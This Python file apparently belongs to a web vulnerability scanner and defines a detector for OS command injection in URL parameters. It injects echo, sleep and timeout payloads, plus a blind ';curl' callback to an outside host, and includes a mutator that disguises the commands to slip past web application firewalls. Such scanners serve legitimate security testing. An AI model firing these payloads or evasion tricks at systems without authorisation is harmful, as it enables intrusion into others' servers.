# core/oob/rce.py

import time
import uuid
import random
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

from core.oob.oob_registry import registry
from core.models import Finding
from core.validator import validate_finding
from core.scoring import get_base_score, calculate_risk


class RCEDetector:

    def __init__(self, request_engine):
        self.request_engine = request_engine

    # ==========================================================
    # WAF Evasion Mutator (UNCHANGED)
    # ==========================================================

    def _mutate(self, payload):
        mutations = []

        mutations.append(payload.replace("sleep", "sl/**/eep"))
        mutations.append(payload.replace("echo", "ec/**/ho"))
        mutations.append(payload.replace("curl", "cu/**/rl"))
        mutations.append(payload.replace("wget", "wg/**/et"))

        mutations.append("".join(
            c.upper() if random.random() > 0.5 else c.lower()
            for c in payload
        ))

        mutations.append(payload.replace(" ", "${IFS}"))
        mutations.append(payload.replace(" ", "%09"))

        mutations.append(payload.replace(";", "%3B"))
        mutations.append(payload.replace("&&", "%26%26"))

        return list(set(mutations))

    # ==========================================================
    # ORIGINAL INJECT FUNCTION (UNCHANGED)
    # ==========================================================

    def _inject(self, url, param, payload):
        parsed = urlparse(url)
        params = parse_qs(parsed.query)

        if param not in params:
            return None

        params[param] = [params[param][0] + payload]
        new_query = urlencode(params, doseq=True)

        return urlunparse(parsed._replace(query=new_query))

    # ==========================================================
    # RESPONSE ANOMALY SCORING (UNCHANGED)
    # ==========================================================

    def _anomaly_score(self, baseline, new_response):
        try:
            base_body = baseline.get("body", "")
            new_body = new_response.get("body", "")

            if not base_body or not new_body:
                return 0.0

            length_diff = abs(len(base_body) - len(new_body))
            ratio = length_diff / max(len(base_body), 1)

            status_diff = 1 if baseline.get("status_code") != new_response.get("status_code") else 0

            return min(1.0, ratio + (0.3 * status_diff))

        except Exception:
            return 0.0

    # ==========================================================
    # DETECT (HARDENED – LOGIC PRESERVED + SAFE CAP)
    # ==========================================================

    def detect(self, url):

        findings = []

        parsed = urlparse(url)
        params = parse_qs(parsed.query)

        if not params:
            return findings

        # ------------------------------------------------------
        # SAFE ADDITIVE: INTERNAL REQUEST CAP PER URL
        # ------------------------------------------------------
        MAX_REQUESTS = 60
        request_count = 0

        def safe_get(u):
            nonlocal request_count
            if request_count >= MAX_REQUESTS:
                return None
            request_count += 1
            return self.request_engine.get(u)

        # ------------------------------------------------------

        baseline_response = safe_get(url)
        if baseline_response is None:
            return findings  # always a list

        # ------------------------------------------------------
        # OOB Settings (SAFE + DOES NOT REMOVE CONFIRM LOGIC)
        # ------------------------------------------------------
        # IMPORTANT: change this to your listener-accessible IP from victim perspective
        OOB_BASE_URL = "http://test.loopteck.com/oob.php"
        
        # Non-blocking by default. If you want a short confirmation window, set to 6.
        CONFIRM_WAIT_SECONDS = 0   # <-- set to 6 to wait up to 6 seconds

        # ------------------------------------------------------

        for param in params:

            # Stop early if budget exhausted
            if request_count >= MAX_REQUESTS:
                break

            marker = "RCE" + uuid.uuid4().hex[:6]

            # ==========================================================
            # 1️⃣ Echo-Based RCE (STRICT CONFIRMATION)
            # ==========================================================

            echo_payloads = [
                f";echo {marker}",
                f"&& echo {marker}",
                f"| echo {marker}",
                f"& echo {marker}"
            ]

            for payload in echo_payloads:

                variants = [payload] + self._mutate(payload)

                for variant in variants:

                    injected = self._inject(url, param, variant)
                    if not injected:
                        continue

                    response = safe_get(injected)
                    if response is None:
                        break

                    body = response.get("body", "")
                    baseline_body = baseline_response.get("body", "")
                    original_value = params[param][0]

                    is_simple_reflection = (
                        original_value in body and
                        marker in body and
                        body.count(marker) <= body.count(original_value)
                    )

                    if (
                        marker in body
                        and marker not in baseline_body
                        and not is_simple_reflection
                    ):

                        base = get_base_score("critical")
                        conf = 0.99
                        risk = calculate_risk(base, conf)

                        findings.append(validate_finding(Finding(
                            vuln_type="rce_echo_confirmed",
                            severity="critical",
                            parameter=param,
                            url=injected,
                            confidence=conf,
                            risk_score=risk
                        )))
                        break

                else:
                    continue
                break

            # ==========================================================
            # 2️⃣ Time-Based Linux RCE (STRICT TIMING + ANOMALY)
            # ==========================================================

            linux_payloads = [
                ";sleep 5",
                "&& sleep 5",
                "| sleep 5"
            ]

            for payload in linux_payloads:

                variants = [payload]  # no mutation for time-based

                for variant in variants:

                    injected = self._inject(url, param, variant)
                    if not injected:
                        continue

                    start = time.time()
                    response = safe_get(injected)
                    if response is None:
                        break

                    elapsed = time.time() - start
                    anomaly = self._anomaly_score(baseline_response, response)

                    if elapsed >= 4.5 and anomaly >= 0.3:

                        base = get_base_score("critical")
                        conf = 0.95
                        risk = calculate_risk(base, conf)

                        findings.append(validate_finding(Finding(
                            vuln_type="rce_time_based_linux",
                            severity="critical",
                            parameter=param,
                            url=injected,
                            confidence=conf,
                            risk_score=risk
                        )))
                        break

                else:
                    continue
                break

            # ==========================================================
            # 3️⃣ Time-Based Windows RCE (STRICT TIMING + ANOMALY)
            # ==========================================================

            windows_payloads = [
                "&& timeout 5",
                "& timeout 5"
            ]

            for payload in windows_payloads:

                variants = [payload]  # no mutation for time-based

                for variant in variants:

                    injected = self._inject(url, param, variant)
                    if not injected:
                        continue

                    start = time.time()
                    response = safe_get(injected)
                    if response is None:
                        break

                    elapsed = time.time() - start
                    anomaly = self._anomaly_score(baseline_response, response)

                    if elapsed >= 4.5 and anomaly >= 0.3:

                        base = get_base_score("critical")
                        conf = 0.95
                        risk = calculate_risk(base, conf)

                        findings.append(validate_finding(Finding(
                            vuln_type="rce_time_based_windows",
                            severity="critical",
                            parameter=param,
                            url=injected,
                            confidence=conf,
                            risk_score=risk
                        )))
                        break

                else:
                    continue
                break

            # ==========================================================
            # 4️⃣ Blind OOB Attempt (LOG ATTEMPT + OPTIONAL CONFIRM)
            # ==========================================================

            # Stop if budget exhausted
            if request_count >= MAX_REQUESTS:
                break

            token = uuid.uuid4().hex[:8]
            oob_url = f"{OOB_BASE_URL}/{token}"

            # Register token before injection
            registry.register(token, timeout=60)

            # Limit payloads to reduce request explosion
            base_payload = f";curl {oob_url}"
            variants = [base_payload] + self._mutate(base_payload)[:2]

            for variant in variants:

                injected = self._inject(url, param, variant)
                if not injected:
                    continue

                response = safe_get(injected)
                if response is None:
                    break

                # Always log the attempt (non-blocking)
                base = get_base_score("high")
                conf = 0.75
                risk = calculate_risk(base, conf)

                findings.append(validate_finding(Finding(
                    vuln_type="rce_oob_attempt",
                    severity="high",
                    parameter=param,
                    url=injected,
                    confidence=conf,
                    risk_score=risk
                )))

                # OPTIONAL: short confirm window (kept, not removed)
                if CONFIRM_WAIT_SECONDS > 0:
                    confirmed = False
                    for _ in range(CONFIRM_WAIT_SECONDS):
                        if registry.is_confirmed(token):
                            confirmed = True
                            break
                        time.sleep(1)

                    if confirmed:
                        base = get_base_score("critical")
                        conf = 0.99
                        risk = calculate_risk(base, conf)

                        findings.append(validate_finding(Finding(
                            vuln_type="rce_oob_confirmed",
                            severity="critical",
                            parameter=param,
                            url=injected,
                            confidence=conf,
                            risk_score=risk
                        )))

                break  # only one OOB injection per param

        return findings